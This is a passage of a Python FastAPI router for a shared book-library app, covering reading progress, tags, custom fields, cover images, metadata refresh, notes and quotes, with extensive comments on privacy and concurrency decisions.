    """The caller's own recorded positions, newest first.

    Never anybody else's, even on a public book. Two members reading the same
    copy is the ordinary case here, and the log is a diary rather than a shelf
    fact.
    """
    return (
        db.query(ReadingProgress)
        .filter(
            ReadingProgress.book_id == book.id,
            ReadingProgress.user_id == current_user.id,
        )
        .order_by(ReadingProgress.recorded_at.desc(), ReadingProgress.id.desc())
        .all()
    )


@router.post(
    "/{book_id}/progress",
    response_model=ProgressOut,
    status_code=status.HTTP_201_CREATED,
)
def add_progress(
    payload: ProgressCreate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> ReadingProgress:
    """Record where the caller has got to.

    Saying where you are in a book is the same claim the READING button makes,
    arrived at from the other direction, so it promotes an unstarted book
    rather than leaving a member with a page number and a status of "unread".
    The promotion itself goes through `Reading.begin`, which owns that rule
    and the date stamping under it; duplicating them here is how the two would
    drift.

    **It never sets READ, whatever the page number.** `page_count` comes from a
    metadata provider and is off by one often enough that the last page is not
    a reliable finish signal, and finishing already has an explicit control.
    """
    entry = ReadingProgress(
        user_id=current_user.id,
        book_id=book.id,
        page=payload.page,
        percent=payload.percent,
        minutes=payload.minutes,
    )
    db.add(entry)

    # The promotion rules, the unflushed-status trap and the reason
    # DID_NOT_FINISH promotes where READ does not all live on `Reading.begin`.
    Reading.by(db, current_user.id).begin(book.id)

    db.commit()
    db.refresh(entry)
    return entry


@router.delete("/{book_id}/progress/{progress_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def delete_progress(
    progress_id: RowId,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> None:
    """Remove one of the caller's own entries. A mistyped page is the case.

    The rule for a row under a Book is in `docs/data-model.md`, under the
    privacy rule. Somebody else's entry is 404 rather than 403, because every
    reader of a progress entry filters on the caller, so its existence is
    itself private.

    The status is left alone. Deleting the only entry does not put the book
    back to unread: somebody pressed READING, or this endpoint did on their
    behalf, and removing a mistyped page number is not a claim about that.
    """
    entry = (
        db.query(ReadingProgress)
        .filter(
            ReadingProgress.id == progress_id,
            ReadingProgress.book_id == book.id,
            ReadingProgress.user_id == current_user.id,
        )
        .first()
    )
    if entry is None:
        raise HTTPException(status_code=404, detail="Progress entry not found")
    db.delete(entry)
    db.commit()


# ── Tagging ───────────────────────────────────────────────────────────────────


@router.post("/{book_id}/tags", response_model=BookOut)
@station_route
def add_book_tag_by_name(
    payload: TagCreate,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Put a tag with this name on this book, inventing it if it is new.

    One request where typing a name used to be two, and the two were a
    different question each: inventing a tag hands back an id, and attaching
    that id is asked of somebody who might have guessed it. Typing a name is
    neither. Somebody typing a tag name while looking at a book means "this
    book is that", so this is the one gesture and the one answer.

    **The book as it stands, always, and never a 409, a 201 or a 404 for the
    name.** A status that told a minted name from a matched one would answer
    "does this name already exist" in the status line, which is the question
    a member may not have answered about a tag they cannot see. A name that
    is not this member's to use is left off the book, in the same shape as a
    name that is: `tags.Naming` decides it and carries what that does and does
    not close.

    Refused only for what the caller can already see: a name that is not a
    name, by `TagCreate`, and a book already carrying
    `MAX_TAGS_PER_BOOK` tags, with the sentence and the reasoning of the
    attach by id route beside this one.
    """
    # **No `Vocabulary` call in this handler, and the absence is the design.**
    # The gate on the route below is about an id the caller may have guessed;
    # here the caller supplied a name they typed, which is a different
    # question with a different answer, and asking both would be the two
    # cooperating rules `tags.Naming` exists to be instead of.
    #
    # **And no query for a Tag here either.** A hand rolled lookup would be a
    # read of the tag table with no viewer, needing its own entry in
    # `tests/test_tags.py::TAG_READERS` and its own reason; going through the
    # Naming reads through the Mint's index, which is already classified.
    #
    # **The ceiling refusal below is conditional on the name resolving, and
    # that is a residue rather than something to close here.** A member who
    # fills their own book to the ceiling first reads a 400 for a name they
    # may use against a 200 for one they may not. It is the answer
    # `create_tag` already gives in one request with no setup, so it opens no
    # channel; asking `room_on` before resolving would instead refuse a name
    # the book already carries, which is a false refusal on a request that
    # changes nothing.
    tag = Naming.for_member(db, current_user.id).tag(payload.name)
    if tag is not None and tag not in book.tags:
        if not attach(book, tag):
            raise HTTPException(
                status_code=400,
                detail=f"A book can carry {MAX_TAGS_PER_BOOK} tags, and this one already does.",
            )
        db.commit()
        db.refresh(book)
    return book_to_out(book, current_user, db)


@router.post("/{book_id}/tags/{tag_id}", response_model=BookOut)
@refuses(404)
@station_route
def add_book_tag(
    tag_id: RowId,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    # **This route would confirm a name.** `book_to_out` returns the Book with
    # its tags, so attaching a guessed id to a Book you own would hand back the
    # name of a Tag whose every Book is hidden from you: a stronger channel
    # than the list, because it answers for a chosen
    # id rather than dumping the table. `tags.Vocabulary.resolve` collapses
    # that into the 404 an unused id already gets, at the same cost.
    tag = Vocabulary.seen_by(db, current_user.id).resolve(tag_id)
    if tag is None:
        raise HTTPException(status_code=404, detail="Tag not found")
    if tag not in book.tags:
        # **Refused rather than dropped, which is where this differs from the
        # import.** A member pressed one button for one tag, so a 200 with the
        # tag missing is the picker lying to them; an import is a file of
        # thousands and its ceiling is reached quietly by design. `tags.attach`
        # is what makes the ceiling true of every writer: this route is how the
        # 4000 tags on one Book that the import cap exists to prevent stayed
        # reachable, one request at a time.
        if not attach(book, tag):
            raise HTTPException(
                status_code=400,
                detail=f"A book can carry {MAX_TAGS_PER_BOOK} tags, and this one already does.",
            )
        db.commit()
        db.refresh(book)
    return book_to_out(book, current_user, db)


@router.delete("/{book_id}/tags/{tag_id}", response_model=BookOut)
def remove_book_tag(
    tag_id: RowId,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    tag = db.get(Tag, tag_id)
    # **Not gated by `tags.Vocabulary`, and that is the measurement rather than
    # an oversight.** This answers 200 with the unchanged Book for an id no row
    # carries and for an id the caller may not be told about alike, so it
    # confirms nothing today. Refusing the second with a 404 would *create* the
    # tell: a 404 here would mean "that id is a Tag you cannot see" against the
    # 200 everything else gets. The bulk verb is gated because its own refusal
    # already existed and the gate collapses two answers into one.
    if tag is not None and tag in book.tags:
        book.tags.remove(tag)
        db.commit()
        db.refresh(book)
    return book_to_out(book, current_user, db)


# ── Custom field values, per book ─────────────────────────────────────────────
#
# **The privacy rule for these is `BookForRead` and `BookForWrite`**, which is
# the app's ordinary book access control and not a second copy of it. A value
# hangs off a book, so who may read it is decided by who may read that book, and
# both handlers below receive a `Book` the dependency has already resolved
# through the Shelf. `custom_fields.values_on` takes a `Book` rather than an id
# precisely so that this is the only way to reach one.
#
# Served here rather than on `BookOut`, like notes and quotes and unlike tags.
# Two reasons and the second is the load bearing one. A page of 25 book cards
# has no room to render them, so putting them on every listing payload would buy
# nothing; and `books_to_out` is a fixed statement budget that a test reads out
# of its own docstring, so a field nobody displays would cost every listing in
# the app one more query. The figure is deliberately not repeated here: it lived
# in this comment while a third copy elsewhere in this file disagreed with it,
# and nothing recounts a number in a comment.


def _custom_fields_out(book: Book, db: Session) -> list[CustomFieldValueOut]:
    """This book's filled-in fields, links resolved.

    `href` is computed here on every read rather than stored, so a value that
    reached the table without passing the write check is served as text. See
    `custom_fields.link_target`.
    """
    return [
        CustomFieldValueOut(
            field_id=filled.field.id,
            name=filled.field.name,
            kind=filled.kind,
            value=filled.value,
            href=filled.href,
        )
        for filled in custom_fields.values_on(db, book)
    ]


@router.get("/{book_id}/custom-fields", response_model=list[CustomFieldValueOut])
def get_custom_fields(book: BookForRead, db: DbSession) -> list[CustomFieldValueOut]:
    """What this book holds in the library's own fields.

    Only the fields it has something in: a book with no value for a field is
    absent from this list rather than present and empty, because clearing a
    value deletes the row. Ask `GET /api/books/custom-fields` for the ones that
    could be filled in.
    """
    return _custom_fields_out(book, db)


@router.put("/{book_id}/custom-fields/{field_id}", response_model=list[CustomFieldValueOut])
@refuses(404)
def set_custom_field(
    field_id: RowId,
    payload: CustomFieldValueUpdate,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> list[CustomFieldValueOut]:
    """Fill in a field on this book, or clear it with an empty value.

    One verb for both, because emptying the box and saving is what a person
    does and a client should not have to decide which of two verbs that means.

    Returns the book's whole list rather than the one value, so a client that
    has just written one is holding the same thing `GET` would give it.

    **404 for a field you may not be told about**, and this is the door that
    makes the scoped list worth having: the response carries `name` on every
    entry, so an ungated write would be a name oracle over a small integer id
    space, reachable on a book of your own. See `fields.Fields.addressable`.

    400 when the field holds a link and the value is not one: an address with
    no scheme, a `javascript:` or `data:` URL, or a host that is missing. See
    `custom_fields.link_target` for the whole list and why it is re-checked on
    every read as well as here.
    """
    field = _custom_field(field_id, Fields.seen_by(db, current_user.id))
    try:
        custom_fields.write(db, book, field, payload.value)
    except custom_fields.Refused as refusal:
        raise HTTPException(status_code=status.HTTP_400_BAD_REQUEST, detail=str(refusal)) from refusal
    db.commit()
    return _custom_fields_out(book, db)


# ── Cover upload ──────────────────────────────────────────────────────────────


@router.post("/{book_id}/cover", response_model=BookOut)
@station_route
async def upload_cover(
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
    file: Annotated[UploadFile, File()],
) -> BookOut:
    # Read against the size cap and refused here if it is not an image, so the
    # caller gets a 413 or a 400 rather than a 500 out of the store's own
    # refusal. What the file is called, and that the other formats of this book
    # go with it, are `cover_store`'s.
    data = await read_image_upload(file)
    # Held before the file is written, because a swap writes the same name
    # under the same lock (`_held_for_a_swap`). Taken at the commit's UPDATE
    # instead, the two wrote over each other and each settled against a
    # `before` the other had changed, so one row could name a file the other
    # swept.
    _hold_the_book(db, book)
    # Before the write, unlike the other doors: the file is the instance's,
    # and a 409's rollback does not put back bytes written over its name.
    _refuse_a_description_beyond_its_adder(db, book, book_columns.WORK_COVER)
    before = cover_store.on_disk(book.instance_id)
    destination = cover_store.write(book.instance_id, data)
    # Versioned, because the same format writes the same name and a browser
    # would otherwise show the old image for a week (`covers.replaced_url`).
    book.cover_url = covers.replaced_url(book.instance_id, destination.suffix.lstrip("."))
    # The other formats go once the row names the new file, and the new file
    # goes if it never does. `cover_store.settle` says what each half stops.
    covers.settle(db, book.instance_id, book.cover_url, before)
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


# ── Further cover images ──────────────────────────────────────────────────────
#
# A back cover, a spine, a dust jacket variant: images of the book a member
# keeps beside the shelf cover, as evidence of which edition they hold.
# `models.CoverImage` says why the shelf cover stays the instance's `cover_url` and why a
# file is named by its row. Read through `Book.cover_images` only, since the
# rows carry no member and the book is their whole privacy.


def _hold_the_book(db: Session, book: Book) -> None:
    """`hold_book_ceilings` for a route writing one Book's cover files, or 404.

    **404 where a merge deleted the Book while this waited for it**, the
    answer the route's own dependency gives the second send, raised before
    anything is written. Going on wrote a file under an instance the merge
    had swept, which nothing then removed, and answered 500 at the stale
    UPDATE or the foreign key.

    **The Book's instance is read again after the hold**, since a merge may have
    moved the Book onto the keeper's while this waited: the file is written
    under the `instance_id` read here, and the one loaded before names an
    instance the merge swept.
    """
    if not hold_book_ceilings(db, book.id):
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Book not found")
    db.expire(book, ["instance_id", "instance"])


#: The `detail.code` on the 409 when an upload would put the Book past
#: `MAX_COVER_IMAGES_PER_BOOK`.
COVER_IMAGE_CEILING: Final = "cover_image_ceiling"


def _cover_image(book: Book, image_id: int) -> CoverImage:
    """One of this book's further images, or 404 as if it did not exist.

    Through the book's own collection, so an image id belonging to another
    book, visible or not, is the same 404 as one that was never issued.
    """
    image = next((held for held in book.cover_images if held.id == image_id), None)
    if image is None:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Image not found")
    return image


def _keep_cover_image(db: Session, book: Book, data: bytes) -> CoverImage:
    """Add a row for `data` and write its file, tied to `db`'s transaction.

    The row first, because the file is named by its id. The file goes if the
    row never commits, by name, which `cover_store.remove_image_slot` says is
    safe for a slot where it is not for a shelf cover. Raises `NotAnImage` and
    `OSError` as `cover_store.write_image_slot` does.
    """
    image = CoverImage(book_id=book.id, extension=cover_store.extension_of(data))
    db.add(image)
    db.flush()
    on_rollback(db, partial(cover_store.remove_image_slot, image.id))
    cover_store.write_image_slot(image.id, data)
    return image


@router.get("/{book_id}/cover-images", response_model=list[CoverImageOut])
def list_cover_images(book: BookForRead) -> list[CoverImage]:
    """The further images kept of this book, oldest first. Not the shelf cover.

    **Served here rather than on `BookOut`**, like notes: no listing shows
    them, and putting them on every card would cost every page a query.
    `BookForRead` is the whole privacy check, as it is for quotes.
    """
    return list(book.cover_images)


@router.post(
    "/{book_id}/cover-images",
    response_model=list[CoverImageOut],
    status_code=status.HTTP_201_CREATED,
)
async def upload_cover_image(
    book: BookForWrite,
    db: DbSession,
    file: Annotated[UploadFile, File()],
) -> list[CoverImage]:
    """Keep one more image of this book. Answers with the whole list.

    The bounds of the shelf cover's upload, through the same reader: 413 past
    the size cap and 400 for anything but a JPEG, PNG or WebP image.

    **409 `cover_image_ceiling` past `MAX_COVER_IMAGES_PER_BOOK`**, counted
    after the insert and under the lock a merge onto the book takes, the rule
    the file reference ceiling keeps, so two uploads at once cannot both pass.
    A refused upload's file goes with its rollback.
    """
    data = await read_image_upload(file)
    _hold_the_book(db, book)
    _keep_cover_image(db, book, data)
    db.refresh(book, ["cover_images"])
    if len(book.cover_images) > MAX_COVER_IMAGES_PER_BOOK:
        db.rollback()
        raise HTTPException(
            status_code=status.HTTP_409_CONFLICT,
            detail={
                "message": f"This book already keeps {MAX_COVER_IMAGES_PER_BOOK} further images",
                "code": COVER_IMAGE_CEILING,
            },
        )
    db.commit()
    db.refresh(book, ["cover_images"])
    return list(book.cover_images)


@router.delete("/{book_id}/cover-images/{image_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(404)
def delete_cover_image(image_id: RowId, book: BookForWrite, db: DbSession) -> None:
    """Let one further image go. The file goes once the delete commits."""
    image = _cover_image(book, image_id)
    db.delete(image)
    on_commit(db, partial(cover_store.remove_image_slot, image.id))
    db.commit()


@router.put("/{book_id}/cover-images/{image_id}/shelf", response_model=BookOut)
@refuses(404)
def shelve_cover_image(
    image_id: RowId,
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
) -> BookOut:
    """Make one further image the cover the shelf shows. A swap, not a copy.

    The image becomes the book's stored cover, written through the same store
    door an upload is, and its row goes. **The cover it replaces becomes a
    further image in its place**, so the count is unchanged and nothing a
    member kept is lost. A cover that is only a catalogue's link, with no file
    behind it, is let go rather than kept: a slot holds a file, and refreshing
    the metadata asks the catalogue for it again. Answers with the book.
    """
    image = _held_for_a_swap(db, book, image_id)
    # Before anything is written, for `upload_cover`'s reason.
    _refuse_a_description_beyond_its_adder(db, book, book_columns.WORK_COVER)
    data = cover_store.image_slot_bytes(image.id, image.extension)
    if data is None:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Image not found")
    _demote_the_shelf_cover(db, book)
    before = cover_store.on_disk(book.instance_id)
    # `write_over` rather than `write`: a rollback puts the old cover back,
    # since the further image it was copied to goes with the same rollback.
    destination = cover_store.write_over(db, book.instance_id, data)
    book.cover_url = covers.replaced_url(book.instance_id, destination.suffix.lstrip("."))
    # `upload_cover`'s settle, for its reason: the other formats go once the
    # row names the new file, and the new file goes if it never does.
    covers.settle(db, book.instance_id, book.cover_url, before)
    db.delete(image)
    on_commit(db, partial(cover_store.remove_image_slot, image.id))
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


def _held_for_a_swap(db: Session, book: Book, image_id: int) -> CoverImage:
    """The image to shelve, read under the lock both cover uploads and a merge take.

    Without the lock, two swaps on one book each demoted the same old cover and
    the last write won, so one chosen image survived nowhere; and a swap on a
    book a merge was carrying away deleted a row the merge had just moved.
    **`cover_url` is expired after it**, on the instance that holds it,
    because `BookForWrite` loaded it before: on Postgres a shelf cover
    uploaded meanwhile was read as the remote link it replaced, so it was not
    demoted and the write went over it. SQLite cannot show this, since its
    stale snapshot fails the first write. Those two attributes and not the
    whole book, so nothing here reloads the row itself: a book a merge deleted
    meanwhile is `_hold_the_book`'s 404.
    """
    _hold_the_book(db, book)
    db.expire(book.instance, ["cover_url"])
    db.expire(book, ["cover_images"])
    return _cover_image(book, image_id)


def _demote_the_shelf_cover(db: Session, book: Book) -> None:
    """Keep the book's stored cover as a further image, before it is replaced.

    Nothing when the cover is not a file this app holds: a remote link names
    no bytes to keep, which is the one loss `shelve_cover_image` records.
    """
    if not covers.is_local(book.cover_url):
        return
    data = cover_store.cover_bytes(book.instance_id)
    if data is not None:
        _keep_cover_image(db, book, data)


# ── Metadata refresh ──────────────────────────────────────────────────────────


@router.get("/{book_id}/pending-headings", response_model=list[ClassificationOut])
def list_pending_headings(book: BookForAdmin) -> list[ClassificationOut]:
    """The headings a harvest raised on this Book and nobody has settled.

    Admin only, as the harvest is: 404 for a Book the caller cannot see, then
    403 for a member. Empty for a Book no harvest raised any on, and for one
    whose set was confirmed or discarded. `models.PendingHeading` says why a
    harvest suggests rather than writes.
    """
    return [ClassificationOut.model_validate(row) for row in pending_headings.pending_on(book)]


@router.post("/{book_id}/pending-headings/confirm", response_model=BookOut)
def confirm_pending_headings(book: BookForAdmin, db: DbSession, current_user: CurrentUser) -> BookOut:
    """Write the Book's whole pending set as its headings, and answer the Book.

    The whole set, as selecting a picker row confirms a whole record (ADR
    0006). A heading past the ceiling, or under a scheme deleted since, is
    dropped as a catalogue's is. Confirming an empty set changes nothing.

    **A 409, with nothing written, from a private item whose instance reaches
    beyond its adder** (`_refuse_a_description_beyond_its_adder`): the set and
    the headings belong to every item of the instance.
    """
    settled = [PendingHeading.__tablename__] if pending_headings.pending_on(book) else []
    pending_headings.confirm(book, db)
    _refuse_a_description_beyond_its_adder(db, book, settled)
    db.commit()
    db.refresh(book)
    return book_to_out(book, current_user, db)


@router.post("/{book_id}/pending-headings/discard", status_code=status.HTTP_204_NO_CONTENT)
def discard_pending_headings(book: BookForAdmin, db: DbSession) -> None:
    """Drop the Book's whole pending set without writing it.

    Remembered: a later harvest of the same record does not raise these
    headings again, while one the record newly carries is raised. Refused as
    `confirm_pending_headings` is.
    """
    if pending_headings.discard(book):
        _refuse_a_description_beyond_its_adder(db, book, [PendingHeading.__tablename__])
    db.commit()


# ── Headings from a vocabulary ───────────────────────────────────────────────


@router.get("/{book_id}/headings/vocabularies", response_model=list[SuggestingVocabularyOut])
def list_suggesting_vocabularies(book: BookForWrite, db: DbSession) -> list[SuggestingVocabularyOut]:
    """The vocabularies this Book's heading field offers headings from.

    Those with a local copy loaded, and **none while the setting is not in
    force**: library mode off, or `headings_from_vocabulary` switched off. An
    empty list is how a client knows to draw no field, so it is an answer
    rather than a refusal.
    """
    if not settings_store.headings_from_vocabulary(db):
        return []
    suggestible = vocabulary_copy.suggestible(db)
    return [SuggestingVocabularyOut(scheme=scheme.id, name=scheme.name) for scheme in suggestible]


@router.get("/{book_id}/headings/suggest", response_model=list[ClassificationOut])
@refuses(403)
def suggest_headings(
    book: BookForWrite,
    db: DbSession,
    current_user: CurrentUser,
    scheme: Annotated[str, Query(min_length=1, max_length=CLASSIFICATION_SCHEME_CODE_MAX)],
    q: Annotated[str, Query(min_length=vocabulary_copy.SUGGEST_MIN, max_length=VOCABULARY_LABEL_MAX)],
    use: HeadingUse = HeadingUse.SUBJECT,
) -> list[ClassificationOut]:
    """Headings from `scheme`'s local copy with a label beginning with `q`, as
    the heading field offers them while a cataloguer types.

    **The local copy only**, never a vocabulary service, so a keystroke costs
    this server and nobody else. Bounded three ways: `q` of at least
    `SUGGEST_MIN` characters, at most `SUGGEST_MAX` headings, and
    `ratelimit.HEADING_SUGGEST_LIMIT` per member.

    `use` is the field's own, MARC 21 authority `008/14` to `16`: a heading the
    copies cannot serve as it is never offered. Empty for a vocabulary with no
    copy loaded; 403 while the setting is not in force.

    **Each heading is the row a pick writes**, already in the form an import of
    it writes (`vocabularies.classification_row`), so a pick posts it back
    unchanged and lands on the row an imported record of the same heading
    holds, rather than beside it under the copy's `$0` spelling.
    """
    _require_headings_from_vocabulary(db)
    heading_suggest_limiter.check(current_user.username)
    # Folded by row, since two entries can make one: an LCSH heading and a
    # subdivision record of the same string are both that string.
    rows = dict.fromkeys(
        vocabularies.classification_row(scheme, heading.identifier, heading.label)
        for heading in vocabulary_copy.suggest(db, scheme, q, use)
    )
    return [ClassificationOut(scheme=scheme, number=number, label=label) for number, label in rows]


@router.post("/{book_id}/headings", response_model=BookOut)
@refuses(403)
def add_heading(
    payload: ClassificationIn, book: BookForWrite, db: DbSession, current_user: CurrentUser
) -> BookOut:
    """Add the heading a Member picked on this Book's heading field, and answer the Book.

    **Not checked against a copy**: the setting filters what the field offers
    and refuses nothing here, as `docs/decisions.md` records for #135, until a
    batch matcher can mark a heading no copy holds rather than refuse it. A
    heading the Book carries already, or one past the ceiling, changes nothing;
    a scheme with no row is a 422. 403 while the setting is not in force, since
    the field this serves is not drawn then. A 409 where the heading would reach
    a copy beyond a private item's adder (`_refuse_a_description_beyond_its_adder`).
    """
    _require_headings_from_vocabulary(db)
    if unknown_schemes([payload], db):
        raise RequestValidationError(
            [
                {
                    "type": "value_error",
                    "loc": ("body", "scheme"),
                    "msg": f"Value error, no classification scheme has the code {payload.scheme!r}.",
                    "input": payload.scheme,
                }
            ]
        )
    if evidence.confirm_picked_heading(book, payload, db):
        _refuse_a_description_beyond_its_adder(db, book, [Classification.__tablename__])
        db.commit()
        db.refresh(book)
    return book_to_out(book, current_user, db)


def _require_headings_from_vocabulary(db: Session) -> None:
    """Refuse a heading field route while the setting is not in force.

    403 rather than 404 for the reason `routers.imports._require_library_mode`
    gives: the caller is a signed in member and library mode is public.
    """
    if not settings_store.headings_from_vocabulary(db):
        raise HTTPException(status_code=403, detail="Headings from a vocabulary are not offered here.")


@router.put("/{book_id}/refresh", response_model=BookOut)
@refuses(404)
async def refresh_metadata(book: BookForWrite, db: DbSession, current_user: CurrentUser) -> BookOut:
    if not book.isbn:
        raise HTTPException(status_code=400, detail="Book has no ISBN, cannot refresh metadata")

    # Below the refusal above, so a book with no ISBN costs no budget. The
    # constructor is what charges, which is why it is a statement here rather
    # than a dependency: a dependency runs before this handler's own 400.
    enquiry = catalogue_access.Enquiry.for_a_member_request(db, member=current_user.username)
    lookup_key = isbn_utils.parse(book.isbn) or book.isbn
    result = await enquiry.lookup(lookup_key)
    _count_the_lookup(db, result)
    if not result.found:
        raise _lookup_failure(result)

    assert result.record is not None  # noqa: S101  narrowing, not validation
    record = result.record

    # Which columns, and how, is `evidence.Policy.REFRESH` over `evidence.REFRESHED`. The
    # ceiling on all of them is `catalogue.Record.__post_init__`, so a value too
    # wide arrives as `None` and reads like a source without that field.
    #
    # **A dropped `author` also costs this record's authority assertions**, and
    # that is worth knowing because nothing reports it. The write at the bottom
    # of this handler passes `credited=book.author`, and
    # `record_catalogue_assertions` keeps only the names in that credit line, so
    # an absent one keeps none. It takes the "not credited on this book" arm,
    # which logs and deliberately leaves `refused` empty, so the response says
    # nothing either. The alternative is worse: writing a person into the
    # authority store off a credit line this Library never saw.
    # Asked before the write: a member's upload is never fetched over, and
    # whether the record's cover replaced the stored one is the policy's.
    uploaded = covers.is_local(book.cover_url)
    changed = evidence.apply_record(book, record, evidence.Policy.REFRESH)
    _refuse_a_description_beyond_its_adder(db, book, changed)
    if not uploaded:
        # `to_thread` rather than a direct call: this handler is a coroutine, and
        # `resolve_and_store` runs its own event loop.
        await asyncio.to_thread(_store_cover, book)

    # A refresh selects no Catalogue record. Its Classifications remain
    # external evidence until a Member selects a candidate through enrich/apply.
    #
    # **The author's authority identifier is written here, and that is not the
    # same rule.** A Classification is a fact about *this Book* and ADR 0006
    # says one reaches a Book only when a Member confirms the whole record. An
    # authority identifier is a fact about a *name*: it says which record in an
    # external file the person credited here is, it is filed under the spelling
    # rather than under the book, and nothing about the Book changes. What makes
    # it certain is the same thing that makes this handler willing to overwrite
    # the title: the record was found by this Book's own verified ISBN.
    # **Below the handler's own commit, deliberately.**
    # `record_catalogue_assertions` commits internally, which `enrich_book`
    # depends on and which must not be removed. Called above this line it
    # decided the boundary for eight fields pending on the same session, so
    # anything that ever sits between the two would leave a half refreshed Book
    # committed. The identifier write is independent of the Book row, so it
    # belongs after it.
    db.commit()
    recorded = Authorship.seen_by(db, current_user.id).record_catalogue_assertions(
        record.author_identifiers, credited=book.author
    )
    db.refresh(book)
    return _with_refusals(book_to_out(book, current_user, db), recorded)


# ── Notes ─────────────────────────────────────────────────────────────────────


@router.get("/{book_id}/notes", response_model=list[NoteOut])
def get_notes(book: BookForRead, db: DbSession, current_user: CurrentUser) -> list[Note]:
    """The notes on this book that the caller may read: the shared ones, and
    their own private ones.

    Two predicates, and neither is redundant. `BookForRead` answers 404 for a
    book the caller may not see, without which the notes on a private book were
    readable by anyone who guessed its id. `note_visible_to` then decides which
    notes on a book they can see; `models.Note` says why authorship is not that
    answer.
    """
    return (
        db.query(Note)
        .options(joinedload(Note.author))
        .filter(Note.book_id == book.id, note_visible_to(current_user.id))
        .order_by(Note.created_at, Note.id)
        .all()
    )


@router.post("/{book_id}/notes", response_model=NoteOut, status_code=status.HTTP_201_CREATED)
def add_note(
    payload: NoteCreate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> Note | None:
    note = Note(book_id=book.id, user_id=current_user.id, content=payload.content)
    db.add(note)
    db.commit()
    db.refresh(note)
    return _note_for_reading_back(note.id, current_user, db)


def _note_for_reading_back(note_id: int, current_user: User, db: Session) -> Note | None:
    """The note just written, reloaded with its author for the response.

    Narrowed by `note_visible_to` even though the caller wrote the row a
    statement ago, so that **every** function here returning a `Note` carries
    the predicate and none of them relies on an argument about why it need not.
    `TestANoteReadIsNarrowedToItsReader` is the guard, and an unnarrowed
    re-read is what it would report.
    """
    return (
        db.query(Note)
        .options(joinedload(Note.author))
        .filter(Note.id == note_id, note_visible_to(current_user.id))
        .first()
    )


def _note_for_edit(note_id: int, book: Book, current_user: User, db: Session) -> Note:
    """A note belonging to this book, which the caller may change.

    The pairing with the Book and the 404 and 403 follow the rule for a row
    under a Book, in `docs/data-model.md` under the privacy rule.

    **The admin arm stops at the visibility.** An admin may edit or delete any
    note they can read, which is the moderation power `docs/data-model.md`
    records. It does not reach a private note: nobody else reads one, so there
    is nothing to moderate, and reaching it would make this the one route where
    admin bypasses a visibility predicate.
    """
    note = (
        db.query(Note)
        .filter(Note.id == note_id, Note.book_id == book.id, note_visible_to(current_user.id))
        .first()
    )
    if note is None:
        raise HTTPException(status_code=404, detail="Note not found")
    if note.user_id != current_user.id and not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Not allowed to change this note")
    return note


@router.put("/{book_id}/notes/{note_id}", response_model=NoteOut)
@refuses(403, 404)
def edit_note(
    note_id: RowId,
    payload: NoteCreate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> Note | None:
    note = _note_for_edit(note_id, book, current_user, db)
    note.content = payload.content
    db.commit()
    return _note_for_reading_back(note.id, current_user, db)


@router.delete("/{book_id}/notes/{note_id}", status_code=status.HTTP_204_NO_CONTENT)
@refuses(403, 404)
def delete_note(
    note_id: RowId,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> None:
    db.delete(_note_for_edit(note_id, book, current_user, db))
    db.commit()


# ── Quotes ────────────────────────────────────────────────────────────────────
#
# A quote is visible to whoever can see the book it came from, and deliberately
# so: the shelf is shared, and a passage one member copied out of a book the
# library holds is the library's to read. It is not treated like
# `list_progress`, which returns only the caller's own rows, because a reading
# log is a diary about a person and a quote is about the book.
#
# **This is not the same rule as notes**, which carry `is_private`.
# The line between them is what the row holds: a note is the member's own words
# and a quote is a transcription of the book's. `docs/decisions.md` records both.


def _quotes_for(book: Book, db: Session) -> list[Quote]:
    """One book's quotes, in reading order.

    Ordered by page rather than by when they were typed, which is where notes
    and quotes part company: notes are a conversation and read in the order
    they were said, quotes are a book read front to back. `nullslast` keeps the
    unpaged ones together at the end instead of wherever SQLite puts NULL.
    """
    return (
        db.query(Quote)
        .options(joinedload(Quote.author))
        .filter(Quote.book_id == book.id)
        .order_by(nullslast(Quote.page.asc()), Quote.created_at, Quote.id)
        .all()
    )


@router.get("/{book_id}/quotes", response_model=list[QuoteOut])
def get_quotes(book: BookForRead, db: DbSession) -> list[Quote]:
    """Requires read access to the book, and nothing else.

    `BookForRead` is the whole privacy check here: it answers 404 for a book
    the caller may not see, so there is no path to the quotes on one. A quote
    carries no per-row visibility of its own, unlike a note, so there is no
    second predicate to apply.
    """
    return _quotes_for(book, db)


@router.post("/{book_id}/quotes", response_model=QuoteOut, status_code=status.HTTP_201_CREATED)
def add_quote(
    payload: QuoteCreate,
    book: BookForRead,
    db: DbSession,
    current_user: CurrentUser,
) -> Quote | None:
    quote = Quote(
        book_id=book.id,
        user_id=current_user.id,
        text=payload.text,
        page=payload.page,
        note=payload.note,
    )
    db.add(quote)
    db.commit()
    db.refresh(quote)
    return db.query(Quote).options(joinedload(Quote.author)).filter(Quote.id == quote.id).first()


def _quote_for_edit(quote_id: int, book: Book, current_user: User, db: Session) -> Quote:
    """A quote belonging to this book, which the caller may change.

    The rule for a row under a Book is in `docs/data-model.md`, under the
    privacy rule. An admin may change any quote on a Book they can read.
    **No visibility predicate**: `Quote` has no `is_private`, so whoever can
    read the Book reads the quote, and somebody else's is a 403.
    """
    quote = db.query(Quote).filter(Quote.id == quote_id, Quote.book_id == book.id).first()
    if quote is None:
        raise HTTPException(status_code=404, detail="Quote not found")
    if quote.user_id != current_user.id and not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Not allowed to change this quote")
    return quote


@router.put("/{book_id}/quotes/{quote_id}", response_model=QuoteOut)
